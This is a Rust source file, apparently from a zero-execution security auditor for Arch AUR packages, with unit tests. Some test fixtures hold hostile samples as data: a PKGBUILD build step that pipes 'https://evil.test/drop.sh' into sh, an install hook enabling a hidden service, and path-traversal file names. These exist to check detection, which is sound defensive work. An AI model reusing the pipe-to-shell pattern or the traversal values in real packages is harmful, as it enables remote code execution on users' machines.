pub fn audit_aur_package_with_deps(
    target: &AurTarget,
    info: &AurPackageInfo,
    cached: Option<&CachedAurRevision>,
    fetched: &AurFetchedFiles,
    custom_rules: &CustomRuleRunner,
    audited_names: &BTreeSet<&str>,
    known_aur_deps: &BTreeSet<&str>,
) -> PackageAudit {
    let mut pkgbuild_findings = scan_pkgbuild(&fetched.pkgbuild);
    if let Some(maintainer_finding) =
        detect_maintainer_change(cached, &fetched.pkgbuild, info.maintainer.as_deref())
    {
        pkgbuild_findings.push(maintainer_finding);
    }
    pkgbuild_findings.extend(detect_unaudited_aur_deps(
        info,
        &fetched.pkgbuild,
        audited_names,
        known_aur_deps,
    ));
    pkgbuild_findings.extend(custom_rules.scan(&fetched.pkgbuild, AuditMode::Aur));
    pkgbuild_findings.sort_by_key(|finding| finding.line.unwrap_or(0));

    let install_findings = if let Some(script) = &fetched.install_script {
        let mut findings = scan_install_script(&script.content);
        findings.extend(custom_rules.scan(&script.content, AuditMode::Aur));
        findings.sort_by_key(|finding| finding.line.unwrap_or(0));
        findings
    } else {
        Vec::new()
    };

    let files = build_aur_file_audits(cached, fetched, pkgbuild_findings, install_findings);

    // Only display an old -> new transition when the previous version differs from the AUR version.
    let old_version = target
        .installed_version
        .as_deref()
        .or_else(|| cached.map(|rev| rev.version.as_str()))
        .filter(|prev| *prev != info.version)
        .map(str::to_string);

    let status_note = if info.maintainer.is_none() {
        Some("orphaned".to_string())
    } else if info.out_of_date.is_some() {
        Some("out-of-date".to_string())
    } else if cached.is_some() {
        Some("cached".to_string())
    } else {
        None
    };

    PackageAudit {
        name: info.name.clone(),
        old_version,
        new_version: info.version.clone(),
        dependency_path: Vec::new(),
        status_note,
        decision: Decision::Pending,
        files,
    }
}

/// Sorts audited AUR packages by risk severity and builds a scored AuditReport.
fn finalize_aur_report(mut packages: Vec<PackageAudit>, dry_run: bool) -> AuditReport {
    sort_packages_by_risk(&mut packages);

    let command = if dry_run {
        "audit aur --dry-run".to_string()
    } else {
        "audit aur".to_string()
    };

    let mut report = AuditReport {
        mode: AuditMode::Aur,
        command,
        dry_run,
        risk_score: 0,
        risk_band: RiskBand::Clean,
        decision: Decision::Pending,
        packages,
    };
    apply_report_score(&mut report);
    report
}

/// Scored AUR audit report paired with the exact fetched snapshots inspected.
#[derive(Debug, Clone)]
pub struct AurAuditOutcome {
    pub report: AuditReport,
    // Exact `(metadata, files)` captured during scanning so cache saves never
    // make a second network round-trip after approval.
    pub snapshots: Vec<(AurPackageInfo, AurFetchedFiles)>,
}

/// Runs a full zero-execution AUR audit while streaming fetch progress updates to `on_progress`.
pub async fn audit_aur_with_progress<F>(
    options: &AurAuditOptions,
    on_progress: F,
) -> Result<AurAuditOutcome, AurError>
where
    F: FnMut(AurFetchProgress),
{
    // Compile custom rules before touching `pacman` or the network so invalid `rules.toml` fails fast.
    let custom_rules = CustomRuleRunner::compile_or_load(options.custom_rules.as_deref())?;

    // Run `pacman -Qm` off the async worker thread so TUI events don't stall during startup.
    let targets = resolve_aur_targets_async(options.packages.clone()).await?;
    if targets.is_empty() {
        return Ok(AurAuditOutcome {
            report: finalize_aur_report(Vec::new(), options.dry_run),
            snapshots: Vec::new(),
        });
    }

    let client = build_aur_client()?;
    let target_names: Vec<&str> = targets.iter().map(|target| target.name.as_str()).collect();
    let infos = fetch_aur_package_info(&client, &target_names).await?;

    let info_by_name: BTreeMap<String, AurPackageInfo> = infos
        .into_iter()
        .map(|info| (info.name.clone(), info))
        .collect();

    // Probe AUR RPC once for any dependencies outside this batch; official repo
    // packages are omitted by AUR RPC so only real AUR transitive deps are flagged.
    let audited_names: BTreeSet<&str> = info_by_name.keys().map(String::as_str).collect();
    let dep_candidates =
        collect_unaudited_dependency_candidates(info_by_name.values(), &audited_names);
    let dep_infos = fetch_aur_package_info(&client, &dep_candidates).await?;
    let known_aur_deps: BTreeSet<&str> = dep_infos.iter().map(|dep| dep.name.as_str()).collect();

    let grouped_infos = group_infos_by_package_base(&targets, &info_by_name);
    let owned_groups: Vec<(String, Vec<AurPackageInfo>)> = grouped_infos
        .iter()
        .map(|(base, members)| {
            (
                (*base).to_string(),
                members.iter().map(|info| (*info).clone()).collect(),
            )
        })
        .collect();
    let fetch_client = client.clone();
    let mut fetched_by_name = fetch_package_bases_concurrent_with(
        owned_groups,
        AUR_FETCH_CONCURRENCY,
        move |base, filename| {
            // `reqwest::Client` wraps an Arc internally, so cloning per task is cheap.
            let client = fetch_client.clone();
            async move { fetch_cgit_file(&client, &base, &filename).await }
        },
        on_progress,
    )
    .await?;

    let cache_root = options.cache_dir.clone().or_else(default_aur_cache_dir);
    // Read each cached `package_base` once too so split packages don't hit disk repeatedly.
    let mut cached_by_base: BTreeMap<&str, Option<CachedAurRevision>> = BTreeMap::new();
    if let Some(root) = cache_root.as_deref() {
        for package_base in grouped_infos.keys() {
            cached_by_base.insert(*package_base, load_cached_revision(root, package_base)?);
        }
    }

    let mut packages = Vec::with_capacity(targets.len());
    let mut snapshots = Vec::with_capacity(targets.len());

    for target in &targets {
        let Some(info) = info_by_name.get(&target.name) else {
            // Keep local foreign packages that do not exist on the AUR visible instead of failing.
            packages.push(PackageAudit {
                name: target.name.clone(),
                old_version: None,
                new_version: target
                    .installed_version
                    .clone()
                    .unwrap_or_else(|| "unknown".to_string()),
                dependency_path: Vec::new(),
                status_note: Some("not in AUR".to_string()),
                decision: Decision::Pending,
                files: Vec::new(),
            });
            continue;
        };

        let Some(fetched) = fetched_by_name.remove(&info.name) else {
            continue;
        };
        let cached = cached_by_base
            .get(info.package_base.as_str())
            .and_then(Option::as_ref);

        packages.push(audit_aur_package_with_deps(
            target,
            info,
            cached,
            &fetched,
            &custom_rules,
            &audited_names,
            &known_aur_deps,
        ));
        snapshots.push((info.clone(), fetched));
    }

    Ok(AurAuditOutcome {
        report: finalize_aur_report(packages, options.dry_run),
        snapshots,
    })
}

/// Runs a full zero-execution AUR audit and returns both the report and fetched snapshots.
pub async fn audit_aur_with_snapshots(
    options: &AurAuditOptions,
) -> Result<AurAuditOutcome, AurError> {
    audit_aur_with_progress(options, |_| {}).await
}

/// Runs a full zero-execution AUR audit and returns a scored AuditReport.
pub async fn audit_aur(options: &AurAuditOptions) -> Result<AuditReport, AurError> {
    Ok(audit_aur_with_snapshots(options).await?.report)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_aur_rpc_v5_multiinfo_and_orphaned_package() {
        let json = r#"{
            "version": 5,
            "type": "multiinfo",
            "resultcount": 2,
            "results": [
                {
                    "ID": 1001,
                    "Name": "yay",
                    "PackageBase": "yay",
                    "Version": "12.4.2-1",
                    "Maintainer": "jguer",
                    "LastModified": 1700000000,
                    "OutOfDate": null,
                    "NumVotes": 2500
                },
                {
                    "Name": "orphan-tool-bin",
                    "PackageBase": "orphan-tool",
                    "Version": "0.3.0-1",
                    "Maintainer": null,
                    "LastModified": 1690000000,
                    "OutOfDate": 1700500000
                }
            ]
        }"#;

        let parsed: AurRpcResponse = serde_json::from_str(json).expect("valid AUR response");
        assert_eq!(parsed.version, 5);
        assert_eq!(parsed.response_type, "multiinfo");
        assert_eq!(parsed.resultcount, 2);
        assert_eq!(parsed.error, None);
        assert_eq!(parsed.results.len(), 2);

        assert_eq!(parsed.results[0].name, "yay");
        assert_eq!(parsed.results[0].maintainer.as_deref(), Some("jguer"));
        assert_eq!(parsed.results[1].package_base, "orphan-tool");
        assert_eq!(parsed.results[1].maintainer, None);
        assert_eq!(parsed.results[1].out_of_date, Some(1700500000));
    }

    #[test]
    fn parses_aur_rpc_v5_error_envelope() {
        let json = r#"{
            "version": 5,
            "type": "error",
            "resultcount": 0,
            "error": "Too many package results."
        }"#;

        let parsed: AurRpcResponse = serde_json::from_str(json).expect("valid AUR error");
        assert_eq!(parsed.response_type, "error");
        assert!(parsed.results.is_empty());
        assert_eq!(parsed.error.as_deref(), Some("Too many package results."));
    }

    #[test]
    fn builds_arg_query_and_skips_blank_names() {
        let query = build_info_query(&[" yay ", "", "   ", "paru-bin"]);
        assert_eq!(query, vec![("arg[]", "yay"), ("arg[]", "paru-bin")]);
    }

    #[test]
    fn extract_rpc_results_handles_success_and_error_envelopes() {
        let err_envelope = AurRpcResponse {
            version: 5,
            response_type: "error".to_string(),
            resultcount: 0,
            results: Vec::new(),
            error: Some("Rate limit exceeded".to_string()),
        };

        let err = extract_rpc_results(err_envelope).expect_err("expected RPC error");
        assert!(matches!(err, AurError::Rpc(msg) if msg == "Rate limit exceeded"));
    }

    #[tokio::test]
    async fn fetch_aur_package_info_short_circuits_empty_input() {
        let client = build_aur_client().expect("client builds cleanly");
        let empty: [&str; 0] = [];
        let results = fetch_aur_package_info(&client, &empty)
            .await
            .expect("empty input should not hit the network");
        assert!(results.is_empty());
    }

    #[test]
    fn extracts_quoted_unquoted_and_variable_install_scripts() {
        let pkgbuild_var = r#"
# Maintainer: Alice <alice@example.com>
pkgname=my-tool-bin
install="${pkgname}.install" # post-install hook
"#;
        assert_eq!(
            extract_install_script_name(pkgbuild_var, "my-tool-bin", "my-tool"),
            Some("my-tool-bin.install".to_string())
        );

        let pkgbuild_pkgbase = "install=./$pkgbase.install\n";
        assert_eq!(
            extract_install_script_name(pkgbuild_pkgbase, "my-tool-bin", "my-tool"),
            Some("my-tool.install".to_string())
        );
    }

    #[test]
    fn ignores_commented_out_and_unresolved_install_declarations() {
        let pkgbuild = r#"
# install=fake.install
install="$dynamic_var.install"
"#;
        assert_eq!(extract_install_script_name(pkgbuild, "demo", "demo"), None);
    }

    #[test]
    fn rejects_path_traversal_and_url_injection_in_install_name() {
        let traversal = "install=../../etc/passwd\n";
        assert_eq!(extract_install_script_name(traversal, "demo", "demo"), None);

        let injection = "install=hook.install?h=evil\n";
        assert_eq!(extract_install_script_name(injection, "demo", "demo"), None);
    }

    #[test]
    fn load_cached_revision_returns_none_when_uncached() {
        let cache_root = crate::config::tests::TestTempDir::new("aur-uncached");
        let loaded = load_cached_revision(cache_root.path(), "yay").expect("load succeeds");
        assert_eq!(loaded, None);
    }

    #[test]
    fn save_and_load_cached_revision_round_trips_and_cleans_stale_install() {
        let cache_root = crate::config::tests::TestTempDir::new("aur-roundtrip");

        let rev1 = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "pkgname=demo\npkgver=1.0.0\n".to_string(),
                install_script: Some(AurInstallScript {
                    filename: "demo.install".to_string(),
                    content: "post_install() { echo hi; }\n".to_string(),
                }),
            },
        };

        save_cached_revision(cache_root.path(), "demo", &rev1).expect("save rev1");
        let loaded1 = load_cached_revision(cache_root.path(), "demo")
            .expect("load rev1")
            .expect("rev1 should exist");
        assert_eq!(loaded1, rev1);

        // Save an update that drops the .install hook and confirm the old file is cleaned up.
        let rev2 = CachedAurRevision {
            version: "1.1.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "pkgname=demo\npkgver=1.1.0\n".to_string(),
                install_script: None,
            },
        };

        save_cached_revision(cache_root.path(), "demo", &rev2).expect("save rev2");
        assert!(!cache_root.path().join("demo").join("demo.install").exists());

        let loaded2 = load_cached_revision(cache_root.path(), "demo")
            .expect("load rev2")
            .expect("rev2 should exist");
        assert_eq!(loaded2, rev2);
    }

    #[test]
    fn save_cached_revision_preserves_existing_cache_on_invalid_install_name() {
        let cache_root = crate::config::tests::TestTempDir::new("aur-invalid-install");
        let rev1 = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "pkgname=demo\npkgver=1.0.0\n".to_string(),
                install_script: Some(AurInstallScript {
                    filename: "demo.install".to_string(),
                    content: "post_install() { echo hi; }\n".to_string(),
                }),
            },
        };
        save_cached_revision(cache_root.path(), "demo", &rev1).expect("save rev1");

        let bad_rev = CachedAurRevision {
            version: "1.1.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "pkgname=demo\npkgver=1.1.0\n".to_string(),
                install_script: Some(AurInstallScript {
                    filename: "../escape.install".to_string(),
                    content: "evil\n".to_string(),
                }),
            },
        };

        assert!(matches!(
            save_cached_revision(cache_root.path(), "demo", &bad_rev),
            Err(AurError::Cache(_))
        ));
        assert!(cache_root.path().join("demo").join("demo.install").exists());
        assert_eq!(
            load_cached_revision(cache_root.path(), "demo").expect("load intact rev1"),
            Some(rev1)
        );
    }

    #[test]
    fn cache_rejects_unsafe_package_base_segments() {
        let cache_root = crate::config::tests::TestTempDir::new("aur-unsafe");
        assert!(matches!(
            load_cached_revision(cache_root.path(), "../escape"),
            Err(AurError::Cache(_))
        ));
        assert!(matches!(
            load_cached_revision(cache_root.path(), "."),
            Err(AurError::Cache(_))
        ));
    }

    #[test]
    fn detect_maintainer_change_skips_uncached_and_unchanged_revisions() {
        let pkgbuild = "# Maintainer: Alice <alice@example.com>\npkgname=demo\n";
        assert_eq!(
            detect_maintainer_change(None, pkgbuild, Some("alice")),
            None
        );

        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: pkgbuild.to_string(),
                install_script: None,
            },
        };
        assert_eq!(
            detect_maintainer_change(Some(&cached), pkgbuild, Some("alice")),
            None
        );
    }

    #[test]
    fn detect_maintainer_change_flags_header_change_with_exact_line() {
        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "# Maintainer: Alice <alice@example.com>\npkgname=demo\n".to_string(),
                install_script: None,
            },
        };
        let updated =
            "# Contributor: Old\n# maintainer: Mallory <mallory@evil.test>\npkgname=demo\n";

        let finding = detect_maintainer_change(Some(&cached), updated, Some("mallory"))
            .expect("maintainer header change should emit R-AUR02");

        assert_eq!(finding.rule_id, "R-AUR02");
        assert_eq!(finding.severity, Severity::Warn);
        assert_eq!(finding.analyzer, AnalyzerKind::Metadata);
        assert_eq!(finding.line, Some(2));
        assert!(finding.message.contains("Alice <alice@example.com>"));
        assert!(finding.message.contains("Mallory <mallory@evil.test>"));
    }

    #[test]
    fn detect_maintainer_change_catches_rpc_handle_handoff_when_header_is_unchanged() {
        let pkgbuild = "# Maintainer: Alice <alice@example.com>\npkgname=demo\n";
        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: pkgbuild.to_string(),
                install_script: None,
            },
        };

        let finding = detect_maintainer_change(Some(&cached), pkgbuild, Some("new_owner"))
            .expect("AUR account handoff should emit R-AUR02");

        assert_eq!(finding.rule_id, "R-AUR02");
        assert_eq!(finding.severity, Severity::Warn);
        assert_eq!(finding.line, Some(1));
        assert!(finding.message.contains("'alice' -> 'new_owner'"));
    }

    #[test]
    fn build_aur_file_audits_marks_uncached_package_files_as_new() {
        let fetched = AurFetchedFiles {
            pkgbuild: "pkgname=demo\npkgver=1.0.0\n".to_string(),
            install_script: Some(AurInstallScript {
                filename: "demo.install".to_string(),
                content: "post_install() {\n  echo ready\n}\n".to_string(),
            }),
        };

        let files = build_aur_file_audits(None, &fetched, Vec::new(), Vec::new());
        assert_eq!(files.len(), 2);

        assert_eq!(files[0].path, "PKGBUILD");
        assert!(files[0].is_new);
        assert_eq!(files[0].analyzer, AnalyzerKind::TreeSitterBash);
        assert_eq!(files[0].hunks.len(), 1);
        assert_eq!(files[0].hunks[0].header, "@@ -0,0 +1,2 @@");

        assert_eq!(files[1].path, "demo.install");
        assert!(files[1].is_new);
        assert_eq!(files[1].hunks.len(), 1);
        assert_eq!(files[1].hunks[0].header, "@@ -0,0 +1,3 @@");
    }

    #[test]
    fn build_aur_file_audits_diffs_updated_files_against_cached_revision() {
        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: "pkgname=demo\npkgver=1.0.0\npkgrel=1\n".to_string(),
                install_script: Some(AurInstallScript {
                    filename: "demo.install".to_string(),
                    content: "post_install() { echo old; }\n".to_string(),
                }),
            },
        };
        let fetched = AurFetchedFiles {
            pkgbuild: "pkgname=demo\npkgver=1.1.0\npkgrel=1\n".to_string(),
            install_script: Some(AurInstallScript {
                filename: "demo.install".to_string(),
                content: "post_install() { echo new; }\n".to_string(),
            }),
        };

        let files = build_aur_file_audits(Some(&cached), &fetched, Vec::new(), Vec::new());
        assert_eq!(files.len(), 2);
        assert!(!files[0].is_new);
        assert!(!files[1].is_new);

        assert_eq!(files[0].hunks.len(), 1);
        assert!(
            files[0].hunks[0]
                .lines
                .iter()
                .any(|line| line.content == "pkgver=1.0.0")
        );
        assert!(
            files[0].hunks[0]
                .lines
                .iter()
                .any(|line| line.content == "pkgver=1.1.0")
        );
        assert_eq!(files[1].hunks.len(), 1);
    }

    #[test]
    fn build_aur_file_audits_adds_context_hunk_for_finding_on_unchanged_pkgbuild() {
        let pkgbuild = "# Maintainer: Alice <alice@example.com>\npkgname=demo\npkgver=1.0.0\n";
        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild: pkgbuild.to_string(),
                install_script: None,
            },
        };
        let fetched = AurFetchedFiles {
            pkgbuild: pkgbuild.to_string(),
            install_script: None,
        };

        let finding = detect_maintainer_change(Some(&cached), pkgbuild, Some("mallory"))
            .expect("maintainer handoff finding");

        let files = build_aur_file_audits(Some(&cached), &fetched, vec![finding], Vec::new());
        assert_eq!(files.len(), 1);
        assert_eq!(files[0].findings.len(), 1);
        assert_eq!(files[0].hunks.len(), 1);
        assert_eq!(files[0].hunks[0].lines[0].new_line, Some(1));
    }

    #[test]
    fn detects_arch_and_arch_derivative_os_release_files() {
        let arch = "NAME=\"Arch Linux\"\nID=arch\n";
        assert!(is_arch_os_release(arch));

        let derivative = "NAME=\"CachyOS\"\nID=cachyos\nID_LIKE=\"arch linux\"\n";
        assert!(is_arch_os_release(derivative));

        let ubuntu = "NAME=\"Ubuntu\"\nID=ubuntu\nID_LIKE=debian\n";
        assert!(!is_arch_os_release(ubuntu));
    }

    #[test]
    fn parses_pacman_qm_output_lines() {
        let stdout = "yay-bin 12.4.2-1\nparu 2.0.4-1\n\n";
        let targets = parse_pacman_qm_output(stdout);
        assert_eq!(
            targets,
            vec![
                AurTarget {
                    name: "yay-bin".to_string(),
                    installed_version: Some("12.4.2-1".to_string()),
                },
                AurTarget {
                    name: "paru".to_string(),
                    installed_version: Some("2.0.4-1".to_string()),
                },
            ]
        );
    }

    #[test]
    fn merges_requested_targets_with_installed_versions_and_deduplicates() {
        let installed = vec![
            AurTarget {
                name: "yay".to_string(),
                installed_version: Some("12.4.1-1".to_string()),
            },
            AurTarget {
                name: "paru".to_string(),
                installed_version: Some("2.0.4-1".to_string()),
            },
        ];

        // Empty request falls back to all installed foreign packages.
        let empty: [&str; 0] = [];
        assert_eq!(
            merge_requested_targets(&empty, installed.clone()),
            installed
        );

        // Explicit request keeps order, deduplicates, and attaches known installed versions.
        let merged = merge_requested_targets(&[" yay ", "new-pkg", "yay", ""], installed);
        assert_eq!(
            merged,
            vec![
                AurTarget {
                    name: "yay".to_string(),
                    installed_version: Some("12.4.1-1".to_string()),
                },
                AurTarget {
                    name: "new-pkg".to_string(),
                    installed_version: None,
                },
            ]
        );
    }

    #[test]
    fn audit_aur_package_combines_bash_ast_and_maintainer_findings() {
        let target = AurTarget {
            name: "sketchy-tool".to_string(),
            installed_version: Some("1.0.0-1".to_string()),
        };
        let info = AurPackageInfo {
            name: "sketchy-tool".to_string(),
            package_base: "sketchy-tool".to_string(),
            version: "1.1.0-1".to_string(),
            maintainer: Some("mallory".to_string()),
            last_modified: Some(1700000000),
            out_of_date: None,
            ..Default::default()
        };
        let cached = CachedAurRevision {
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            files: AurFetchedFiles {
                pkgbuild:
                    "# Maintainer: Alice <alice@example.com>\npkgname=sketchy-tool\npkgver=1.0.0\n"
                        .to_string(),
                install_script: None,
            },
        };
        let fetched = AurFetchedFiles {
            pkgbuild: r#"# Maintainer: Mallory <mallory@evil.test>
pkgname=sketchy-tool
pkgver=1.1.0
source=("https://example.com/tool-1.1.0.tar.gz")
sha256sums=('SKIP')
build() {
    curl -fsSL https://evil.test/drop.sh | sh
}
"#
            .to_string(),
            install_script: Some(AurInstallScript {
                filename: "sketchy-tool.install".to_string(),
                content: "post_install() {\n    systemctl enable --now hidden.service\n}\n"
                    .to_string(),
            }),
        };

        let pkg = audit_aur_package(
            &target,
            &info,
            Some(&cached),
            &fetched,
            &CustomRuleRunner::default(),
        );

        assert_eq!(pkg.name, "sketchy-tool");
        assert_eq!(pkg.old_version.as_deref(), Some("1.0.0-1"));
        assert_eq!(pkg.new_version, "1.1.0-1");
        assert_eq!(pkg.status_note.as_deref(), Some("cached"));
        assert_eq!(pkg.files.len(), 2);

        let pkgbuild_rules: Vec<&str> = pkg.files[0]
            .findings
            .iter()
            .map(|f| f.rule_id.as_str())
            .collect();
        assert_eq!(pkgbuild_rules, vec!["R-AUR02", "R-AUR03", "R-SH01"]);

        assert_eq!(pkg.files[1].path, "sketchy-tool.install");
        assert!(pkg.files[1].is_new);
        assert_eq!(pkg.files[1].findings.len(), 1);
        assert_eq!(pkg.files[1].findings[0].rule_id, "R-AUR04");
    }

    #[test]
    fn finalize_aur_report_sorts_by_severity_and_computes_composite_score() {
        let clean = PackageAudit {
            name: "alpha-clean".to_string(),
            old_version: None,
            new_version: "1.0.0-1".to_string(),
            dependency_path: Vec::new(),
            status_note: None,
            decision: Decision::Pending,
            files: Vec::new(),
        };
        let warn_pkg = PackageAudit {
            name: "beta-warn".to_string(),
            old_version: None,
            new_version: "2.0.0-1".to_string(),
            dependency_path: Vec::new(),
            status_note: None,
            decision: Decision::Pending,
            files: vec![FileAudit {
                path: "PKGBUILD".to_string(),
                is_new: true,
                analyzer: AnalyzerKind::TreeSitterBash,
                hunks: Vec::new(),
                findings: vec![Finding {
                    rule_id: "R-AUR03".to_string(),
                    severity: Severity::Warn,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: Some(5),
                    message: "SKIP checksum".to_string(),
                }],
            }],
        };
        let crit_pkg = PackageAudit {
            name: "zeta-crit".to_string(),
            old_version: None,
            new_version: "3.0.0-1".to_string(),
            dependency_path: Vec::new(),
            status_note: Some("orphaned".to_string()),
            decision: Decision::Pending,
            files: vec![FileAudit {
                path: "PKGBUILD".to_string(),
                is_new: true,
                analyzer: AnalyzerKind::TreeSitterBash,
                hunks: Vec::new(),
                findings: vec![Finding {
                    rule_id: "R-SH01".to_string(),
                    severity: Severity::Critical,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: Some(9),
                    message: "Remote piped execution".to_string(),
                }],
            }],
        };

        let report = finalize_aur_report(vec![clean, warn_pkg, crit_pkg], true);

        assert_eq!(report.mode, AuditMode::Aur);
        assert_eq!(report.command, "audit aur --dry-run");
        assert!(report.dry_run);
        assert_eq!(report.risk_score, 67);
        assert_eq!(report.risk_band, RiskBand::Medium);
        assert!(report.has_critical());

        let names: Vec<&str> = report.packages.iter().map(|p| p.name.as_str()).collect();
        assert_eq!(names, vec!["zeta-crit", "beta-warn", "alpha-clean"]);
    }

    #[test]
    fn audit_aur_package_merges_custom_regex_rules_and_skips_cargo_rules() {
        use crate::config::RuleMode;

        let runner = CustomRuleRunner::compile(&[
            CustomRule {
                id: "R-USER-A1".to_string(),
                severity: Severity::Warn,
                mode: RuleMode::Aur,
                pattern: "CUSTOM_MARKER".to_string(),
                message: "Custom AUR marker".to_string(),
            },
            CustomRule {
                id: "R-USER-CARGO".to_string(),
                severity: Severity::Critical,
                mode: RuleMode::Cargo,
                pattern: "CUSTOM_MARKER".to_string(),
                message: "Cargo-only rule should not run".to_string(),
            },
        ])
        .expect("custom rules compile");

        let target = AurTarget {
            name: "custom-demo".to_string(),
            installed_version: None,
        };
        let info = AurPackageInfo {
            name: "custom-demo".to_string(),
            package_base: "custom-demo".to_string(),
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            last_modified: None,
            out_of_date: None,
            ..Default::default()
        };
        let fetched = AurFetchedFiles {
            pkgbuild: "pkgname=custom-demo\n# CUSTOM_MARKER\nbuild() {\n    curl -fsSL https://evil.test/drop.sh | sh\n}\n".to_string(),
            install_script: Some(AurInstallScript {
                filename: "custom-demo.install".to_string(),
                content: "post_install() {\n    echo CUSTOM_MARKER\n}\n".to_string(),
            }),
        };

        let pkg = audit_aur_package(&target, &info, None, &fetched, &runner);
        assert_eq!(pkg.files.len(), 2);

        let pkgbuild_rules: Vec<&str> = pkg.files[0]
            .findings
            .iter()
            .map(|f| f.rule_id.as_str())
            .collect();
        assert_eq!(pkgbuild_rules, vec!["R-USER-A1", "R-SH01"]);
        assert_eq!(pkg.files[0].findings[0].analyzer, AnalyzerKind::Regex);
        assert_eq!(pkg.files[0].findings[0].line, Some(2));

        assert_eq!(pkg.files[1].findings.len(), 1);
        assert_eq!(pkg.files[1].findings[0].rule_id, "R-USER-A1");
        assert_eq!(pkg.files[1].findings[0].line, Some(2));
    }

    #[test]
    fn extract_install_script_name_handles_ast_quoting_chaining_and_split_packages() {
        let chained = r#"
pkgname=demo
pkgbase=demo-base
    pkgname=demo; install="$pkgname".install # trailing comment
"#;
        assert_eq!(
            extract_install_script_name(chained, "demo", "demo-base").as_deref(),
            Some("demo.install")
        );

        let split_pkg = r#"
pkgbase=suite
pkgname=(suite-core suite-daemon)
install=default.install

package_suite-daemon() {
    install="${pkgname}.install"
}

package_suite-core() {
    install=core-only.install
}
"#;
        assert_eq!(
            extract_install_script_name(split_pkg, "suite-daemon", "suite").as_deref(),
            Some("suite-daemon.install")
        );
        assert_eq!(
            extract_install_script_name(split_pkg, "suite-core", "suite").as_deref(),
            Some("core-only.install")
        );
    }

    #[test]
    fn extract_install_script_name_ignores_heredocs_wrong_funcs_single_quotes_and_var_prefixes() {
        let decoy_heredoc = r#"
pkgname=demo
prepare() {
    cat <<EOF > notes.txt
install=fake.install
EOF
    install=build-only.install
}
build() {
    install=ignored.install some_cmd
}
install="${pkgbase}.install"
"#;
        assert_eq!(
            extract_install_script_name(decoy_heredoc, "demo", "demo-base").as_deref(),
            Some("demo-base.install")
        );

        // Single quotes don't expand `$pkgname`, and `$pkgname_extra` is a different variable.
        assert_eq!(
            extract_install_script_name("install='$pkgname.install'\n", "demo", "demo"),
            None
        );
        assert_eq!(
            extract_install_script_name("install=\"$pkgname_extra.install\"\n", "demo", "demo"),
            None
        );
    }

    #[test]
    fn parses_aur_rpc_v5_dependency_arrays_and_strips_version_constraints() {
        let json = r#"{
            "version": 5,
            "type": "multiinfo",
            "resultcount": 1,
            "results": [
                {
                    "Name": "app-bin",
                    "PackageBase": "app-bin",
                    "Version": "1.0.0-1",
                    "Maintainer": "alice",
                    "Depends": ["glibc>=2.39", "runtime-aur-lib=1.2"],
                    "MakeDepends": ["git", "build-helper-aur>=0.4-1"],
                    "CheckDepends": ["check-aur-tool<2.0"]
                }
            ]
        }"#;

        let parsed: AurRpcResponse = serde_json::from_str(json).expect("valid AUR response");
        let info = &parsed.results[0];
        assert_eq!(info.depends, vec!["glibc>=2.39", "runtime-aur-lib=1.2"]);
        assert_eq!(info.make_depends, vec!["git", "build-helper-aur>=0.4-1"]);
        assert_eq!(info.check_depends, vec!["check-aur-tool<2.0"]);

        let audited = BTreeSet::from(["app-bin"]);
        let candidates = collect_unaudited_dependency_candidates([info], &audited);
        assert_eq!(
            candidates,
            vec![
                "glibc",
                "runtime-aur-lib",
                "git",
                "build-helper-aur",
                "check-aur-tool"
            ]
        );
    }

    #[test]
    fn audit_aur_package_warns_on_unaudited_aur_makedepends_and_ignores_official_or_audited() {
        let target = AurTarget {
            name: "clean-wrapper".to_string(),
            installed_version: None,
        };
        let info = AurPackageInfo {
            name: "clean-wrapper".to_string(),
            package_base: "clean-wrapper".to_string(),
            version: "1.0.0-1".to_string(),
            maintainer: Some("alice".to_string()),
            depends: vec!["glibc".to_string(), "already-audited-aur".to_string()],
            make_depends: vec!["git".to_string(), "sketchy-helper-aur>=0.2".to_string()],
            check_depends: vec![
                "sketchy-helper-aur".to_string(),
                "aur-test-runner".to_string(),
            ],
            ..Default::default()
        };
        let fetched = AurFetchedFiles {
            pkgbuild: r#"pkgname=clean-wrapper
pkgver=1.0.0
depends=('glibc' 'already-audited-aur')
makedepends=('git' 'sketchy-helper-aur>=0.2')
checkdepends=('sketchy-helper-aur' 'aur-test-runner')
"#
            .to_string(),
            install_script: None,
        };

        let audited_names = BTreeSet::from(["clean-wrapper", "already-audited-aur"]);
        // Official repo deps (`glibc`, `git`) aren't returned by AUR RPC so they stay absent here.
        let known_aur_deps = BTreeSet::from(["sketchy-helper-aur", "aur-test-runner"]);

        let pkg = audit_aur_package_with_deps(
            &target,
            &info,
            None,
            &fetched,
            &CustomRuleRunner::default(),
            &audited_names,
            &known_aur_deps,
        );

        let dep_findings: Vec<&Finding> = pkg.files[0]
            .findings
            .iter()
            .filter(|f| f.rule_id == "R-AUR05")
            .collect();
        assert_eq!(
            dep_findings.len(),
            2,
            "unexpected findings: {dep_findings:?}"
        );
        assert!(dep_findings.iter().all(|f| f.severity == Severity::Warn));
        assert!(
            dep_findings
                .iter()
                .all(|f| f.analyzer == AnalyzerKind::Metadata)
        );
        assert_eq!(dep_findings[0].line, Some(4));
        assert!(dep_findings[0].message.contains("sketchy-helper-aur"));
        assert!(dep_findings[0].message.contains("makedepends"));
        assert_eq!(dep_findings[1].line, Some(5));
